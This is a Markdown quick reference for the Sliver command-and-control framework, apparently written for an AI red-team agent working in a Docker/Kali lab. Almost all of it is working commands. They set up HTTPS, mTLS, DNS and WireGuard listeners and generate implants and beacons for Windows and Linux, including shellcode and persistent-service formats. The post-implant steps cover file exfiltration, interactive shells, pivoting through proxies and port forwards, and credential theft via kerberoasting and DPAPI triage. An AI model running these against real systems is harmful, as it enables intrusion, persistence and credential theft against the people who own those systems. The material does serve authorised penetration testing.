<!-- From Decepticon v2.2.2 (Apache-2.0), modified for Oddjob. -->

# Sliver C2 Quick Reference

## Server Setup

```bash
# Server runs automatically in c2-sliver container — no manual start needed.
# Start the C2 infrastructure:
#   docker compose up -d

# On first boot, the entrypoint auto-generates an operator config at:
#   ./.sliver-configs/operator.cfg

# Import operator config (once per testing host container):
sliver-client import ./.sliver-configs/operator.cfg

# Connect from Kali sandbox:
sliver-client
```

## Listener Configuration

### HTTPS Listener
```
https --lhost 0.0.0.0 --lport 443 --domain c2-sliver --cert /path/cert.pem --key /path/key.pem
```

### mTLS Listener
```
mtls --lhost 0.0.0.0 --lport 8888
```

### DNS Listener
```
dns --domains <C2_DOMAIN> --lport 53
```

### WireGuard Listener
```
wg --lhost 0.0.0.0 --lport 51820
```

## Implant Generation

> **ALWAYS use `--skip-symbols`** (faster compile) and **`--save <path>`** (direct save).
> Use `timeout=300` in bash tool — compilation takes 30s-5min.
> Do NOT `cp` the implant after generation — use `--save` to write directly to target dir.

### Session (Interactive)
```
generate --mtls c2-sliver:8888 --os windows --arch amd64 --format exe --skip-symbols --save ./exploit/
generate --https c2-sliver:443 --os windows --arch amd64 --format shellcode --skip-symbols --save ./exploit/
generate --dns c2-sliver --os linux --arch amd64 --skip-symbols --save ./exploit/
```

### Beacon (Async)
```
generate beacon --mtls c2-sliver:8888 --os windows --seconds 30 --jitter 50 --skip-symbols --save ./exploit/
generate beacon --https c2-sliver:443 --os windows --seconds 60 --jitter 30 --skip-symbols --save ./exploit/
```

### Output Formats
| Format | Flag | Use Case |
|--------|------|----------|
| EXE | `--format exe` | Direct execution |
| Shared library | `--format shared` | DLL sideloading |
| Shellcode | `--format shellcode` | Injection, loaders |
| Service | `--format service` | Windows service persistence |

## Post-Implant Operations

### Session Management
```
sessions                    # List sessions
use <SESSION_ID>           # Interact with session
background                 # Background session
sessions -k <SESSION_ID>  # Kill session
```

### Common Operations
```
whoami                     # Current user
getuid                     # User ID
getgid                     # Group ID
pwd                        # Current directory
ls                         # List files
download /path/file.txt    # Download file
upload /local/file /remote/path  # Upload file
execute-assembly /path/SharpHound.exe -c All  # Run .NET assembly
shell                      # Drop to interactive shell
```

### Pivoting
```
# SOCKS proxy through implant
socks5 start -p 1080

# Port forward
portfwd add -b 127.0.0.1:8080 -r <TARGET>:80

# WireGuard tunnel
wg-portfwd add -b 127.0.0.1:445 -r <TARGET>:445
```

### Credential Operations
```
execute-assembly /path/Rubeus.exe kerberoast
execute-assembly /path/SharpDPAPI.exe triage
execute-assembly /path/Seatbelt.exe -group=all
```
